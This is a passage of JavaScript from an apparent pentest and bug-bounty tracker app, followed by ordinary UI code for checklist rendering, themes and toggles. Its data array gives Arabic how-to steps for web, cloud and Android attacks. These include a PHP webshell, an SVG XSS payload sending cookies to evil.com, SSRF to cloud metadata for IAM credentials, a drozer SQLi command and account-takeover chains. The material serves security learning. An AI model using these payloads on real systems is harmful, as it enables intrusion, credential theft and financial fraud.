        {t:"Shadow API Abuse",s:"high",sc:"ابحث عن endpoints غير موثقة في الـ JS files أو استخدم ffuf مع API wordlist أو شوف responses فيها links لـ undocumented endpoints."},
        {t:"Internal API Exposure",s:"high",sc:"جرب: /api/internal/*, /admin/api/*, /private/*. ممكن تلاقي endpoints مفترض تكون internal بس مكشوفة على الـ public."},
        {t:"HTTP Parameter Pollution",s:"medium",sc:"ابعت نفس الـ parameter مرتين: ?user_id=1&user_id=2. بعض الـ servers بياخد الأولى وبعضها الأخيرة. ممكن يستخدم لـ bypass validation."},
        {t:"Hidden Admin Functionality",s:"critical",sc:"جرب: /admin, /api/admin/users, /api/manage/*, /api/superuser/*. أو شوف الـ JS files للـ admin dashboard."},
        {t:"Debug Endpoint Abuse",s:"high",sc:"جرب: /debug, /api/debug/*, /status, /health?verbose=true, /actuator (Spring Boot). ممكن تلاقي environment variables أو heap dump."},
      ]},
      {icon:"&#x1F4E4;",name:"File Upload",sec:"burp",items:[
        {t:"Arbitrary File Upload to RCE",s:"critical",sc:"ارفع PHP/JSP/ASPX بدل image. جرب: تغيير Content-Type لـ image/jpeg مع الاحتفاظ بـ .php extension. أو double extension: evil.php.jpg"},
        {t:"Dangerous File Upload",s:"critical",sc:"ارفع webshell: &lt;?php system($_GET['cmd']); ?&gt; بـ اسم shell.php. لو اتقبل وممكن توصله بـ URL، عندك RCE كامل على الـ server."},
        {t:"SVG XSS Upload",s:"high",sc:"ارفع SVG فيها: &lt;svg&gt;&lt;script&gt;fetch('https://evil.com?c='+document.cookie)&lt;/script&gt;&lt;/svg&gt;. لو الـ app بتعرض الـ SVG مباشرة هيتنفذ الـ XSS."},
        {t:"Polyglot File Upload",s:"high",sc:"عمل file بيشتغل كـ image وكـ PHP في نفس الوقت. EXIF metadata فيها PHP code. لو الـ server بيتحقق من magic bytes بس، هيقبل الـ file."},
        {t:"Path Traversal via filename",s:"high",sc:"في multipart upload، غير الـ filename لـ: ../../etc/crontab أو ../../var/www/html/shell.php. لو الـ server بيكتب بدون sanitize."},
        {t:"SSRF via file upload URL fetch",s:"critical",sc:"الـ app بتقبل URL بدل file upload. ابعت URL داخلية: http://169.254.169.254/latest/meta-data/ (AWS) أو http://localhost:8080/admin"},
      ]},
      {icon:"&#x1F52E;",name:"Rare &amp; Advanced",sec:"burp",items:[
        {t:"SSRF Server-Side Request Forgery",s:"critical",sc:"في أي parameter بياخد URL: ابعت http://169.254.169.254/latest/meta-data/ (AWS IMDS) أو http://localhost:8080. لو رجع response عندك SSRF."},
        {t:"Blind SSRF",s:"high",sc:"مفيش response. استخدم Burp Collaborator أو interactsh: ابعت URL بتاع Collaborator وشوف لو الـ server عمل DNS lookup أو HTTP request."},
        {t:"Stored SSRF",s:"critical",sc:"الـ SSRF بيتخزن ويتنفذ لما يتشغل job. مثال: webhook URL أو profile picture URL. ابعت Collaborator URL وانتظر."},
        {t:"Cache Poisoning",s:"high",sc:"جرب X-Forwarded-Host: evil.com في request لـ cached resource. لو الـ cache خزن الـ response الملوث، كل المستخدمين اللي بعدك هياخدوه."},
        {t:"Cache Deception",s:"high",sc:"جرب: /profile/nonexistent.css أو /account/secret.jpg. لو الـ cache rules قلطت وخزنت sensitive response لأن الـ URL بينتهي بـ static extension."},
        {t:"HTTP Request Smuggling",s:"critical",sc:"جرب CL.TE أو TE.CL: ابعت request بـ Content-Length وTransfer-Encoding في نفس الوقت بقيم conflicting. استخدم Burp HTTP Request Smuggler extension."},
        {t:"Prototype Pollution",s:"high",sc:"في JSON inputs: {\"__proto__\":{\"admin\":true}} أو في URL: ?__proto__[admin]=true. لو الـ JS code vulnerable هتلوث الـ Object prototype."},
        {t:"Insecure Deserialization",s:"critical",sc:"شوف الـ cookies أو hidden fields فيها serialized Java objects (rO0AB). استخدم ysoserial لـ Java أو PHPGGC لـ PHP لعمل malicious payloads."},
        {t:"TOCTOU Time of Check Time of Use",s:"high",sc:"في operations بيتم فيها check ثم action منفصلين: عمل race condition بين الـ check والـ action. مثال: check balance ثم ابعت multiple withdrawals قبل الـ debit."},
        {t:"Webhook Forgery",s:"high",sc:"الـ app بتستقبل webhooks بدون signature verification. ابعت fake webhook: {\"event\":\"payment_complete\",\"amount\":1000} وشوف لو الـ app بتعمله process."},
        {t:"Presigned URL Abuse",s:"high",sc:"الـ presigned URL بتاخد وقت طويل أو بتديه لـ third-party. شوف لو ممكن تعمل enumerate لـ resources تانية على نفس الـ bucket."},
        {t:"Metadata Service Access AWS IMDS",s:"critical",sc:"عبر SSRF: GET http://169.254.169.254/latest/meta-data/iam/security-credentials/. هتاخد temporary AWS credentials وتعمل AWS API calls."},
      ]},
    ]
  },
  {
    id:"infra",
    label:"&#x1F3D7;&#xFE0F;&nbsp; Infrastructure",
    labelClass:"section-infra",
    categories:[
      {icon:"&#x1F3D7;&#xFE0F;",name:"Infrastructure &amp; Cloud",sec:"infra",items:[
        {t:"Subdomain Takeover",s:"critical",sc:"subfinder -d target.com | httpx | grep -i 'NoSuchBucket\\|There is no app\\|404 Not Found on Fastly'. لو subdomain بيشاور على service مش موجودة، سجلها أنت."},
        {t:"Dangling DNS Takeover",s:"high",sc:"شوف CNAME records بتشاور على domains منتهية. dig CNAME sub.target.com ثم تحقق لو الـ destination domain available للتسجيل."},
        {t:"NS Takeover",s:"critical",sc:"NS record بيشاور على nameserver مش موجود. سجل الـ nameserver domain وهتتحكم في كل الـ DNS responses لـ subdomain ده."},
        {t:"MX Takeover",s:"high",sc:"MX record بيشاور على mail server مش موجود. سجله وهتستقبل كل الـ emails الجاية للـ subdomain ده، بما فيها password reset emails."},
        {t:"env Exposure contains secrets",s:"critical",sc:"جرب: https://target.com/.env أو https://api.target.com/.env. لو اتفتح هتلاقي DB_PASSWORD, APP_KEY, AWS_SECRET, STRIPE_SECRET كلها."},
        {t:"Git Exposure with exploitable secrets",s:"critical",sc:"جرب: https://target.com/.git/config. لو اتفتح، نزل الـ repo بـ gitdumper.sh وشوف الـ commit history كلها بما فيها credentials قديمة."},
        {t:"Backup Exposure with sensitive data",s:"high",sc:"جرب: /backup.zip, /backup.sql, /db.sql, /dump.sql, /www.tar.gz. استخدم ffuf مع backup wordlist. لو موجود هتاخد الـ source code أو الـ database."},
        {t:"CICD Artifact Exposure",s:"high",sc:"جرب: /.github/workflows/, /jenkins/, /Jenkinsfile, /gitlab-ci.yml. ممكن تلاقي secrets مكتوبة hardcoded أو pipeline بتعمل deploy بدون auth."},
        {t:"Internal Admin Panel Exposure",s:"critical",sc:"جرب: /admin, /administrator, /manage, /panel, /cpanel على كل الـ subdomains. خاصاً الـ internal ones اللي مفروض متتكشفش على الـ internet."},
        {t:"Cloud Bucket Misconfiguration public read write",s:"critical",sc:"aws s3 ls s3://target-bucket --no-sign-request. لو نجح عندك read access. aws s3 cp test.txt s3://target-bucket/ --no-sign-request لـ write."},
        {t:"Object Enumeration in S3 GCS",s:"high",sc:"aws s3 ls s3://target-bucket/ --recursive --no-sign-request. شوف لو في ملفات حساسة زي backup أو dump أو private keys."},
        {t:"Metadata Service Access IMDS via SSRF",s:"critical",sc:"لو لاقيت SSRF: GET http://169.254.169.254/latest/meta-data/ (AWS) أو http://metadata.google.internal/ (GCP). هتاخد IAM credentials."},
      ]},
    ]
  },
  {
    id:"chains",
    label:"&#x26D3;&#xFE0F;&nbsp; High Impact Chains",
    labelClass:"section-chains",
    categories:[
      {icon:"&#x1F4A5;",name:"Legendary Attack Chains",sec:"chains",items:[
        {t:"WebView XSS to JS Interface to RCE",s:"critical",sc:"(1) اوجد XSS في WebView عبر deep link parameter. (2) استغل addJavascriptInterface لاستدعاء Java method. (3) نفذ Runtime.exec() عبر الـ bridge. النتيجة: RCE كامل."},
        {t:"Deep Link to OAuth Theft to ATO",s:"critical",sc:"(1) الـ app بتستخدم custom scheme بدون verification. (2) سجل نفس الـ scheme. (3) أرسل OAuth link للضحية وapp بتاعتك بتاخد الـ code. (4) حوله لـ token: ATO."},
        {t:"Intent Redirection to Privilege Escalation",s:"critical",sc:"(1) الـ app بتاخد intent من deep link وبتمرره لـ startActivity. (2) ابعت nested intent يفتح admin activity. (3) الـ admin activity بتنفذ بامتيازات الـ app."},
        {t:"File Write to Code Execution",s:"critical",sc:"(1) اوجد Arbitrary File Write. (2) اكتب malicious DEX في app data directory. (3) الـ app بتعمل dynamic code loading من الـ directory ده. (4) code بتاعك بيتنفذ."},
        {t:"SSRF to Internal Access to ATO",s:"critical",sc:"(1) اوجد SSRF في image upload. (2) وصل لـ internal auth service. (3) استغل misconfigured internal endpoint. (4) احصل على admin token: ATO."},
        {t:"Subdomain Takeover to Clickjacking to ATO",s:"critical",sc:"(1) اوجد dangling subdomain. (2) سجله وارفع malicious page. (3) عمل iframe للـ main app. (4) Clickjacking على email change button. (5) غير الـ email: ATO."},
        {t:"Exported Activity to Intent Redirection to Arbitrary File Read",s:"critical",sc:"(1) ابعت intent لـ exported activity. (2) الـ activity بتمرر الـ intent لـ FileProvider. (3) مرر nested intent بـ path traversal. (4) اقرأ أي file في الـ sandbox."},
        {t:"Pending Intent Hijacking to Privilege Escalation",s:"critical",sc:"(1) الـ app بتبعت empty PendingIntent لـ notification service. (2) الـ notification service يملأه بـ malicious action. (3) الـ action بيتنفذ بامتيازات الـ target app."},
        {t:"Zip Slip to Arbitrary File Write to Code Execution",s:"critical",sc:"(1) ارفع zip بـ entry اسمه ../../lib/evil.so. (2) الـ app بتعمل extract وبتكتب الـ .so في /lib. (3) الـ app بتعمل load للـ .so: RCE."},
        {t:"XXE to SSRF to Internal Access",s:"critical",sc:"(1) اوجد XXE في XML endpoint. (2) استخدم XXE لـ SSRF: ENTITY xxe SYSTEM http://internal:8080/admin. (3) الـ server بيجيب الـ internal response ويرجعهولك."},
        {t:"OAuth Redirect Hijacking to Token Theft to ATO",s:"critical",sc:"(1) الـ redirect_uri بتستخدم custom scheme. (2) سجل نفس الـ scheme. (3) أرسل OAuth link للضحية. (4) app بتاعتك بتاخد authorization code. (5) حوله لـ access token: ATO."},
        {t:"Race Condition to Double Spend to Financial Loss",s:"critical",sc:"(1) شوف endpoint بيعمل check balance ثم debit منفصلين. (2) ابعت 50 request في نفس اللحظة بـ Turbo Intruder. (3) كل الـ requests بتشوف نفس الـ balance: withdraw x50."},
        {t:"JWT Forgery to Admin Access to Data Exfiltration",s:"critical",sc:"(1) decode الـ JWT وشوف الـ algorithm. (2) جرب none algorithm أو algorithm confusion. (3) عدل role=admin. (4) وصل لـ admin endpoints وعمل dump للـ database."},
        {t:"Content Provider SQLi to Full Data Exfiltration",s:"critical",sc:"(1) drozer: content --query content://com.target/users --where '1=1 UNION SELECT name,sql FROM sqlite_master--'. (2) احصل على table schemas. (3) اسحب كل الـ data."},
        {t:"StrandHogg to Credential Harvesting to ATO",s:"critical",sc:"(1) عمل malicious app بـ taskAffinity=com.target.app. (2) الـ app بتظهر فوق login screen الـ target. (3) الـ user بيدخل credentials. (4) app بتاعتك بتسرقها: ATO."},
      ]},
    ]
  },
];

/* ── PAGES ── */
const pages=['dashboard','web','mobile','ctf','path','notes','ai','settings'];
const pageNames={dashboard:'Dashboard',web:'Web Checklist',mobile:'Mobile Checklist',ctf:'CTF Labs',path:'Learning Path',notes:'Attack Notes',ai:'AI Assistant',settings:'Settings'};

function go(pg){
  pages.forEach(p=>{
    document.getElementById('pg-'+p).classList.remove('active');
    document.getElementById('ni-'+p).classList.remove('on');
  });
  document.getElementById('pg-'+pg).classList.add('active');
  document.getElementById('ni-'+pg).classList.add('on');
  document.getElementById('bc-text').textContent=pageNames[pg]||pg;
  // animate bars on page enter
  setTimeout(animateBars,80);
  // quick-add context
  const qaBtn=document.getElementById('quick-add-btn');
  if(pg==='notes'){qaBtn.innerHTML='<i class="ti ti-plus"></i> New Note';}
  else if(pg==='ai'){qaBtn.innerHTML='<i class="ti ti-upload"></i> Upload File';}
  else if(pg==='ctf'){qaBtn.innerHTML='<i class="ti ti-flag"></i> Submit Flag';}
  else{qaBtn.innerHTML='<i class="ti ti-plus"></i> New Note';}
}

/* ── SETTINGS TABS ── */
function switchTab(el,tabId){
  ['tab-account','tab-security','tab-appearance','tab-notifications'].forEach(t=>{
    const el2=document.getElementById(t);
    el2.style.display='none';
  });
  el.parentElement.querySelectorAll('.stab').forEach(s=>s.classList.remove('on'));
  const tab=document.getElementById(tabId);
  if(tabId==='tab-account'){tab.style.display='grid';tab.style.gridTemplateColumns='1fr 1fr';}
  else if(tabId==='tab-appearance'){tab.style.display='flex';}
  else if(tabId==='tab-security'){tab.style.display='grid';tab.style.gridTemplateColumns='1fr 1fr';}
  else{tab.style.display='block';}
  el.classList.add('on');
}

/* ── TOAST ── */
function showToast(msg,icon='ti-check',color='var(--green)'){
  const t=document.getElementById('toast');
  const i=document.getElementById('toast-icon');
  document.getElementById('toast-msg').textContent=msg;
  i.className='ti '+icon; i.style.color=color;
  t.classList.add('show');
  clearTimeout(t._t);
  t._t=setTimeout(()=>t.classList.remove('show'),2400);
}

/* ── PROGRESS BARS animate ── */
function animateBars(){
  document.querySelectorAll('.page.active .pr-bar[data-w]').forEach(bar=>{
    bar.style.width='0';
    requestAnimationFrame(()=>{
      setTimeout(()=>{ bar.style.width=bar.dataset.w+'%'; },30);
    });
  });
}
// init on load
window.addEventListener('load',()=>setTimeout(animateBars,150));

/* ── CHECKLIST TOGGLE ── */
document.addEventListener('click',e=>{
  const cli=e.target.closest('.cli');
  if(cli){
    const chk=cli.querySelector('.chk');
    const lbl=cli.querySelector('.cl-name');
    if(!chk)return;
    const isMob=cli.closest('.mob-page');
    const doneColor=isMob?'var(--mob-ac)':'var(--green)';
    if(chk.classList.contains('done')){
      chk.classList.remove('done');
      chk.innerHTML='';
      chk.style.background='';
      chk.style.borderColor='';
      lbl&&lbl.classList.remove('done');
      showToast('Marked as pending','ti-clock','var(--amber)');
    } else {
      chk.classList.add('done');
      chk.innerHTML='<i class="ti ti-check"></i>';
      chk.style.background=doneColor;
      chk.style.borderColor=doneColor;
      lbl&&lbl.classList.add('done');
      showToast('Item completed ✓','ti-check','var(--green)');
    }
  }
});

/* ── TOGGLE SWITCHES ── */
document.addEventListener('click',e=>{
  const tog=e.target.closest('.toggle');
  if(tog&&!tog.closest('.cli')){
    const isOn=tog.classList.contains('on');
    tog.classList.toggle('on',!isOn);
    tog.classList.toggle('off',isOn);
    // 2FA special label
    const lbl=document.getElementById('2fa-lbl');
    if(tog.id==='tog-2fa'&&lbl){
      lbl.textContent=isOn?'Off':'On';
      lbl.style.color=isOn?'var(--red)':'var(--green)';
    }
    showToast(isOn?'Disabled':'Enabled',isOn?'ti-x':'ti-check',isOn?'var(--red)':'var(--green)');
  }
});

/* ── THEMES ── */
const themes={
  dark:{'--bg':'#09090f','--bg2':'#0f1018','--bg3':'#14151f','--bg4':'#1a1b27','--border':'#1e2030','--border2':'#252840','--text':'#e2e4f0','--muted':'#5a5e7a','--faint':'#30334a','--ac':'#7c6bff','--ac2':'#a89fff','--ac3':'#1a1840','--ac4':'#2a2560','--red-bg':'#1f0a0a','--amber-bg':'#1f1400','--green-bg':'#0a1f14','--blue-bg':'#0a0f20'},
  carbon:{'--bg':'#0b0d14','--bg2':'#0f1120','--bg3':'#141826','--bg4':'#1a1f30','--border':'#1e2238','--border2':'#252c48','--text':'#e8eaf6','--muted':'#5c6080','--faint':'#2a2f4a','--ac':'#818cf8','--ac2':'#a5b4fc','--ac3':'#1a1d40','--ac4':'#252860','--red-bg':'#1f0a12','--amber-bg':'#1f1608','--green-bg':'#081f14','--blue-bg':'#080f2a'},
  slate:{'--bg':'#0f172a','--bg2':'#131d35','--bg3':'#182240','--bg4':'#1e2a4a','--border':'#1e3050','--border2':'#263a60','--text':'#e2e8f0','--muted':'#64748b','--faint':'#1e3050','--ac':'#38bdf8','--ac2':'#7dd3fc','--ac3':'#0c2040','--ac4':'#163060','--red-bg':'#1f0a0a','--amber-bg':'#1f1400','--green-bg':'#071f14','--blue-bg':'#071020'},
  light:{'--bg':'#f8fafc','--bg2':'#f1f5f9','--bg3':'#ffffff','--bg4':'#e2e8f0','--border':'#e2e8f0','--border2':'#cbd5e1','--text':'#1e293b','--muted':'#94a3b8','--faint':'#e2e8f0','--ac':'#6366f1','--ac2':'#4f46e5','--ac3':'#eef2ff','--ac4':'#e0e7ff','--red-bg':'#fef2f2','--amber-bg':'#fffbeb','--green-bg':'#f0fdf4','--blue-bg':'#eff6ff'}
};

function applyTheme(name){
  const root=document.documentElement;
  Object.entries(themes[name]).forEach(([k,v])=>root.style.setProperty(k,v));
}

function applyThemeByName(name,el){
  applyTheme(name);
  el.closest('.theme-grid').querySelectorAll('.theme-opt').forEach(o=>o.classList.remove('on'));
  el.classList.add('on');
  const labels={dark:'Dark',carbon:'Carbon',slate:'Slate',light:'Light'};
  showToast('Theme: '+labels[name],'ti-palette','var(--ac2)');
}

/* ── RIPPLE ── */
document.addEventListener('click',e=>{
  const btn=e.target.closest('.btn:not(.btn-ghost),.review-btn,.quick-add');
  if(btn){
    const r=document.createElement('span');
    r.className='ripple';
    const rect=btn.getBoundingClientRect();
    r.style.left=(e.clientX-rect.left-12)+'px';
    r.style.top=(e.clientY-rect.top-12)+'px';
    btn.appendChild(r);
    setTimeout(()=>r.remove(),600);
    if(btn.classList.contains('review-btn'))showToast('Analyzing code for vulnerabilities…','ti-robot','var(--ac2)');
    else if(btn.textContent.includes('Save changes'))showToast('Changes saved','ti-check','var(--green)');
    else if(btn.textContent.includes('Save note'))showToast('Note saved!','ti-notes','var(--ac2)');
    else if(btn.id==='quick-add-btn')showToast('Creating new note…','ti-plus','var(--ac2)');
  }
});

/* ── DANGER BUTTONS ── */
document.addEventListener('click',e=>{
  const db=e.target.closest('.danger-btn');
  if(!db)return;
  if(db.textContent.includes('Revoke')&&!db.textContent.includes('all')){
    const item=db.closest('.session-item');
    if(item){item.style.opacity='.3';setTimeout(()=>item.remove(),350);showToast('Session revoked','ti-x','var(--red)');}
  } else if(!db.textContent.includes('all')){
    showToast('Click again to confirm','ti-alert-triangle','var(--red)');
  }
});

/* ── BELL ── */
document.getElementById('bell-btn').addEventListener('click',()=>{
  showToast('No new notifications','ti-bell','var(--muted)');
  document.querySelector('.ndot')?.remove();
});

/* ── SEARCH ── */
document.getElementById('search-bar').addEventListener('click',()=>{
  const s=document.getElementById('search-bar');
  s.classList.add('active-search');
  showToast('Search coming soon…','ti-search','var(--muted)');
  setTimeout(()=>s.classList.remove('active-search'),1400);
});

/* ── STAT CARDS ── */
document.querySelectorAll('.stat').forEach(s=>{
  s.addEventListener('click',()=>{
    const lbl=s.querySelector('.stat-lbl')?.textContent||s.querySelector('.stat-val')?.textContent;
    if(lbl)showToast(lbl,'ti-chart-bar','var(--ac2)');
  });
});

/* ── CTF CARDS ── */
document.addEventListener('click',e=>{
  const ctf=e.target.closest('.ctf-card');
  if(ctf&&!e.target.closest('.btn')){
    const name=ctf.querySelector('.ctf-name')?.textContent;
    if(name)showToast('Opening: '+name,'ti-flag','var(--amber)');
  }
});

/* ── NOTE CATEGORY SELECT ── */
function selectCat(el){
  el.parentElement.querySelectorAll('.sev').forEach(s=>{s.style.boxShadow='';s.style.transform='';});
  el.style.boxShadow='0 0 0 2px currentColor';
  el.style.transform='scale(1.08)';
  showToast('Category: '+el.textContent,'ti-tag','var(--ac2)');
}

/* ── QUICK ADD ── */
document.getElementById('quick-add-btn').addEventListener('click',()=>showToast('Creating…','ti-plus','var(--ac2)'));



/* ── WEB CHECKLIST RENDERER ── */
(function(){
  const sevLabel={critical:'CRITICAL',high:'HIGH',medium:'MEDIUM',low:'LOW'};
  const sevClass={critical:'sev-c',high:'sev-h',medium:'sev-m',low:'sev-l'};
  let webChecked=JSON.parse(localStorage.getItem('ph_web')||'{}');
  let androidChecked=JSON.parse(localStorage.getItem('ph_android')||'{}');
  let webFilter='all', webQuery='';

  function saveWeb(){localStorage.setItem('ph_web',JSON.stringify(webChecked));}
  function saveAndroid(){localStorage.setItem('ph_android',JSON.stringify(androidChecked));}

  /* ── WEB ── */
  function buildWebChecklist(){
    const container=document.getElementById('web-checklist-container');
    if(!container)return;
    let total=0,done=0;
    let html='';
    D.forEach(cat=>{
      let items=cat.items.filter(item=>{
        const qmatch=!webQuery||item.name.toLowerCase().includes(webQuery)||(item.desc&&item.desc.toLowerCase().includes(webQuery));
        const fmatch=webFilter==='all'||webFilter===item.sev||(webFilter==='unchecked'&&!webChecked[item.id]);
        return qmatch&&fmatch;
      });
      if(!items.length)return;
      total+=items.length;
      const catDone=items.filter(i=>webChecked[i.id]).length;
      done+=catDone;
      html+=`
<div class="w-cat" id="wcat-${cat.id}" style="margin-bottom:10px;">
  <div class="w-cat-hdr" onclick="toggleWCat('${cat.id}')">
    <span style="font-size:16px;">${cat.icon||'🔸'}</span>
    <span class="w-cat-title" style="color:${cat.color||'var(--ac2)'};">${cat.title}</span>
    <span class="w-cat-count">${catDone}/${items.length}</span>
    <span class="w-cat-arrow" id="warr-${cat.id}">▾</span>
  </div>
  <div class="w-items" id="witems-${cat.id}">
    ${items.map(item=>{
      const ck=webChecked[item.id];
      const sc=sevClass[item.sev]||'sev-l';
      return `<div class="w-item${ck?' w-done':''}" id="witem-${item.id}">
        <div class="w-item-main" onclick="toggleWItem('${item.id}')">
          <div class="w-chk${ck?' w-chk-done':''}">${ck?'<i class="ti ti-check"></i>':''}</div>
          <div class="w-item-body">
            <div class="w-item-top">
              <span class="w-item-name">${item.name}</span>
              <span class="sev ${sc}">${sevLabel[item.sev]||item.sev}</span>
              ${item.tags?item.tags.map(t=>`<span class="w-tag">${t}</span>`).join(''):''}
            </div>
            ${item.desc?`<div class="w-item-desc">${item.desc}</div>`:''}
          </div>
          ${item.detail?`<button class="w-expand-btn" onclick="toggleWDet('${item.id}',event)">▶</button>`:''}
        </div>
        ${item.detail?`<div class="w-detail" id="wdet-${item.id}">${item.detail}</div>`:''}
      </div>`;
    }).join('')}
  </div>
</div>`;
    });
    container.innerHTML=html||'<div class="empty-state"><i class="ti ti-search"></i><div class="empty-state-title">مفيش نتائج</div></div>';
    const pct=total?Math.round(done/total*100):0;
    const el=document.getElementById('web-progress-text');
    if(el)el.textContent=`${done} / ${total} items — ${pct}% completed`;
  }

  window.toggleWCat=function(id){
    const items=document.getElementById('witems-'+id);
    const arr=document.getElementById('warr-'+id);
    if(!items)return;
    const open=items.style.display!=='none';
    items.style.display=open?'none':'flex';
    if(arr)arr.textContent=open?'▸':'▾';
  };

  window.toggleWItem=function(id){
    webChecked[id]=!webChecked[id];
    if(!webChecked[id])delete webChecked[id];
    saveWeb();
    buildWebChecklist();
    showToast(webChecked[id]?'Item completed ✓':'Marked as pending','ti-check',webChecked[id]?'var(--green)':'var(--amber)');
  };

  window.toggleWDet=function(id,e){
    e.stopPropagation();
    const det=document.getElementById('wdet-'+id);
    const btn=e.currentTarget;
    if(!det)return;
    const open=det.classList.contains('open');
    det.classList.toggle('open',!open);
    btn.textContent=open?'▶':'▼';
    btn.style.color=open?'var(--muted)':'var(--ac2)';
  };

  /* ── ANDROID ── */
  function buildAndroidChecklist(){
    const container=document.getElementById('android-checklist-container');
    if(!container)return;
    let total=0,done=0;
    const q=(document.getElementById('android-search')?.value||'').toLowerCase();
    let html='';
    androidSections.forEach(section=>{
      section.categories.forEach(cat=>{
        let items=cat.items.filter(item=>!q||item.t.toLowerCase().includes(q)||(item.sc&&item.sc.toLowerCase().includes(q)));
        if(!items.length)return;
        total+=items.length;
        const catId=section.id+'_'+cat.name.replace(/[^a-z0-9]/gi,'_');
        const catDone=items.filter(i=>androidChecked[catId+'_'+i.t]).length;
        done+=catDone;
        const sevC={critical:'sev-c',high:'sev-h',medium:'sev-m',low:'sev-l'};
        const sevL={critical:'CRITICAL',high:'HIGH',medium:'MEDIUM',low:'LOW'};
        html+=`
<div class="w-cat" id="acat-${catId}" style="margin-bottom:10px;">
  <div class="w-cat-hdr mob-hdr" onclick="toggleACat('${catId}')">
    <span style="font-size:16px;">${cat.icon||'📋'}</span>
    <span class="w-cat-title" style="color:var(--mob-ac2);">${cat.name}</span>
    <span class="w-cat-count">${catDone}/${items.length}</span>
    <span class="w-cat-arrow" id="aarr-${catId}">▾</span>
  </div>
  <div class="w-items" id="aitems-${catId}">
    ${items.map(item=>{
      const key=catId+'_'+item.t;
      const ck=androidChecked[key];
      const sc=sevC[item.s]||'sev-l';
      const safeKey=key.replace(/[^a-z0-9]/gi,'_');
      return `<div class="w-item${ck?' w-done':''}">
        <div class="w-item-main" onclick="toggleAItem('${key}')">
          <div class="w-chk mob-chk${ck?' w-chk-done mob-done':''}">${ck?'<i class="ti ti-check"></i>':''}</div>
          <div class="w-item-body">
            <div class="w-item-top">
              <span class="w-item-name">${item.t}</span>
              <span class="sev ${sc}">${sevL[item.s]||item.s}</span>
            </div>
          </div>
          ${item.sc?`<button class="w-expand-btn" onclick="toggleADet('${safeKey}',event)">▶</button>`:''}
        </div>
        ${item.sc?`<div class="w-detail" id="adet-${safeKey}"><strong style="color:var(--mob-ac2);">إزاي تجرب الثغرة:</strong><br>${item.sc}</div>`:''}
      </div>`;
    }).join('')}
  </div>
</div>`;
      });
    });
    container.innerHTML=html||'<div class="empty-state"><i class="ti ti-search"></i><div class="empty-state-title">مفيش نتائج</div></div>';
    const pct=total?Math.round(done/total*100):0;
    const el=document.getElementById('android-progress-text');
    if(el)el.innerHTML=`<i class="ti ti-device-mobile" style="font-size:12px;"></i> ${done} / ${total} — ${pct}%`;
  }

  window.toggleACat=function(id){
    const items=document.getElementById('aitems-'+id);
    const arr=document.getElementById('aarr-'+id);
    if(!items)return;
    const open=items.style.display!=='none';
    items.style.display=open?'none':'flex';
    if(arr)arr.textContent=open?'▸':'▾';
  };

  window.toggleAItem=function(key){
    androidChecked[key]=!androidChecked[key];
    if(!androidChecked[key])delete androidChecked[key];
    saveAndroid();
    buildAndroidChecklist();
    showToast(androidChecked[key]?'Item completed ✓':'Marked as pending','ti-check',androidChecked[key]?'var(--mob-ac)':'var(--amber)');
  };

  window.toggleADet=function(key,e){
    e.stopPropagation();
    const safeKey=key.replace(/[^a-z0-9]/gi,'_');
    const det=document.getElementById('adet-'+safeKey);
    const btn=e.currentTarget;
    if(!det)return;
    const open=det.classList.contains('open');
    det.classList.toggle('open',!open);
    btn.textContent=open?'▶':'▼';
    btn.style.color=open?'var(--muted)':'var(--mob-ac)';
  };

  /* ── FILTER BUTTONS ── */
  window.setWebFilter=function(f,el){
    webFilter=f;
    document.querySelectorAll('.w-filter-btn').forEach(b=>b.classList.remove('active'));
    el.classList.add('active');
    buildWebChecklist();
  };

  /* ── INIT ── */
  window.addEventListener('load',()=>{
    buildWebChecklist();
    buildAndroidChecklist();
    document.getElementById('web-search')?.addEventListener('input',e=>{
      webQuery=e.target.value.trim().toLowerCase();
      buildWebChecklist();
    });
    document.getElementById('android-search')?.addEventListener('input',()=>buildAndroidChecklist());
  });
})();

